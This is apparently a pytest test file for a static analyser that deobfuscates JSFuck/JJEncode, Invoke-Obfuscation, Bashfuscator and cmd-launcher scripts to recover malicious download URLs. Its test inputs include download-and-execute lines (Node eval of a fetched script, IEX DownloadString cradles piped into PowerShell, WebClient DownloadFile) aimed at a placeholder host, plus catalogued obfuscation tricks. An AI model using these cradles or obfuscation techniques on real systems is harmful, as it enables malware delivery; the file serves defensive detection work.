"""Scripts kept in symbols, whitespace, tables of characters or another language's variables (JJEncode / JSFuck,
Invoke-Obfuscation, Bashfuscator, cmd launchers): read statically, as their own interpreter would."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
ms = pytest.importorskip("make_samples", reason="scripts/make_samples.zip not unpacked")

from docutracex.parsers import js_deobf  # noqa: E402
from docutracex.resolve import bat_eval, js_eval, ps_eval, report, sh_eval  # noqa: E402

URL = "https://cdn-update.example.net/factura/etapa2"


def _urls(s) -> list[str]:  # noqa: ANN001
    return [d["url"] for d in s.downloads]


# --- JavaScript -------------------------------------------------------------------------------------------------
def test_jjencode_sample() -> None:
    assert _urls(js_eval.resolve(ms.symbols_jjencode_js().decode())) == [URL + ".exe"]


@pytest.mark.parametrize(("expr", "want"), [
    ('([]+[])["fontcolor"]("x")', '<font color="x"></font>'),
    ('([]+[])["italics"]()', "<i></i>"),
    ('[]["entries"]()+[]', "[object Array Iterator]"),
    ('[]["flat"]["constructor"]("return/x/")()["constructor"]+[]', "function RegExp() { [native code] }"),
    ('(function abc(a, b) {}).name + (function (a, b) {}).length', "abc2"),
])
def test_what_symbol_encoders_take_letters_from(expr: str, want: str) -> None:
    s = js_eval.resolve(f"var r = String({expr}); new ActiveXObject('WScript.Shell').Run(r);")
    assert s.steps[-1]["value"] == repr(want)


def test_a_script_of_symbols_only_gets_a_date_with_letters() -> None:
    assert js_eval.Interp(js_eval.Sinks("javascript"), "[]+[]").only_symbols


def test_a_long_chain_of_additions_is_no_recursion() -> None:
    s = js_eval.resolve("var x = " + "+".join(["'a'"] * 30000) + "; new ActiveXObject('WScript.Shell').Run(x.length);")
    assert not s.errors and s.steps[-1]["value"] == "'30000'"


def test_arrays_with_properties_getters_and_page_elements() -> None:
    code = """
    var a = []; a[-3] = 'https://cdn-update.example.net/'; a.k = atob('ZmFjdHVyYS9ldGFwYTIuZXhl');
    var o = { get u() { return a[-3] + a.k; } };
    var s = document.createElement('script'); s.src = o.u.split('').join(''); document.body.appendChild(s);
    """
    assert _urls(js_eval.resolve(code)) == [URL + ".exe"]


def test_node_response_callbacks() -> None:
    code = """const https = require('https'), fs = require('fs'), cp = require('child_process');
    https.get('https://cdn-update.example.net/a.js', r => { let b = ''; r.on('data', c => b += c); r.on('end', () => eval(b)); });
    https.get('https://cdn-update.example.net/b.exe', r => { const f = fs.createWriteStream('b.exe'); r.pipe(f); f.on('finish', () => cp.exec('b.exe')); });"""
    uses = [d["use"] for d in js_eval.resolve(code).downloads]
    assert uses[0].startswith("runs it as code") and "then runs it" in uses[1]


def test_strings_are_not_joined_across_an_operator() -> None:
    code, _n = js_deobf._t_concat_strings('x = !"" + "a"; y = "b" + "c".length;')
    assert '!"" + "a"' in code and '"b" + "c".length' in code


# --- PowerShell -------------------------------------------------------------------------------------------------
def test_whitespace_sample() -> None:
    s = ps_eval.resolve(ms.ps_whitespace_ps1().decode())
    assert _urls(s) == [URL + ".ps1"]


@pytest.mark.parametrize(("code", "want"), [
    ("$a = 'abc'.Length-1", 2),
    ("${u`RL} = 'x'; $a = ${url}", "x"),
    ("$a = (1 | foreach {2})", 2),
    ("$a = [char[]][int[]]('65 66'.Split(' ')) -join ''", "AB"),
    ("$a = ([string]''.LastIndexOf)[376,250,70] -join ''", "Iex"),
    ("$a = ('ab', 'cd') -split 'b|d' -join ','", "a,,c,"),
    ("$a = 0x4d", 77),
    ("$q = 'abc'; $a = $q[- 1 ..- $q.Length] -join ''", "cba"),
    ("Set 3x 'v'; $a = (Get-Variable 3x).Value", "v"),
    ("$a = ([char]'6' + 1)", 55),
    ("$s = ''; 65..67 | % { $s += [char]$_ }; $a = $s", "ABC"),
    ("$a = 'abc'.ToUpper.Invoke()", "ABC"),
    ("$a = (Get-Variable 'maxim*count').Name.Length -gt 0", True),
])
def test_what_invoke_obfuscation_relies_on(code: str, want: object) -> None:
    it = ps_eval.Interp(ps_eval.Sinks("powershell"), code)
    it.run(code)
    got = it.get("a")
    assert (list(got) if isinstance(got, list) and not isinstance(want, list) and len(got) == 1 and not isinstance(got, str)
            else got) in (want, [want])


def test_code_given_to_a_command_whose_name_is_not_known() -> None:
    s = ps_eval.resolve(f"& ($env:NOPE) '$u = ''{URL}.exe''; (New-Object Net.WebClient).DownloadFile($u, ''x.exe'')'")
    assert _urls(s) == [URL + ".exe"]


# --- cmd launchers ----------------------------------------------------------------------------------------------
def test_powershell_code_in_a_cmd_variable() -> None:
    s = bat_eval.resolve(ms.bat_ps_launcher_bat().decode())
    assert s.stages and URL in s.stages[0].data and "variable %fac%" in s.stages[0].sink


@pytest.mark.parametrize("line", [
    'cmd /c "echo\\$u = \'{u}\'; IEX (New-Object Net.WebClient).DownloadString($u) | powershell -nop IEX $input"',
    'cmd/c"set x=$u = \'{u}\'; IEX (New-Object Net.WebClient).DownloadString($u)&& powershell IEX $env:x"',
    'cmd /c "echo $u = \'{u}\'; IEX (New-Object Net.WebClient).DownloadString($u)| clip&& powershell -sta IEX ([Windows.Clipboard]::GetText())"',
])
def test_the_other_ways_of_handing_it_over(line: str) -> None:
    s = bat_eval.resolve(line.format(u=URL + ".ps1"))
    assert s.stages and URL in s.stages[0].data


# --- shell ------------------------------------------------------------------------------------------------------
def test_character_table_sample() -> None:
    assert _urls(sh_eval.resolve(ms.sh_char_table_sh().decode())) == [URL + ".sh"]


@pytest.mark.parametrize(("code", "want"), [
    ('${*,,}printf "%s" x "${@^^}"', b"x"),
    ("x=abc; printf %s \"${x^}${x~~}\"", b"AbcABC"),
    ("printf %s $[ 36#z + 64#@ ] $(( 2#101 ))", b"975"),
    ('a=( x \\; "y z" ); printf %s "${a[ 2 ]}${#a[@]}"', b"y z3"),
    ("printf %s 'a' | md5sum | cut -b 1-4", b"0cc1\n"),
    ("for i in 2 0; { printf %s $i; }; printf z", b"20z"),
    ("x=1; if true; then printf a; fi; printf b", b"ab"),
    ("rev <<< 'cba' $@", b"abc\n"),
    ("printf %s ${!#}", b"bash"),
])
def test_what_bashfuscator_relies_on(code: str, want: bytes) -> None:
    it = sh_eval.Interp(sh_eval.Sinks("shell"), code)
    assert bytes(it.run(code)) == want


def test_a_literal_sh_c_is_not_a_finding() -> None:
    r = report.run(sh_eval.resolve, "sudo sh -c 'echo deb http://packages.example/ stable main > /etc/apt/x.list'", "x", "sh")
    assert not [f for f in r["findings"] if f["rule"] == "sh_resolved_stages"]
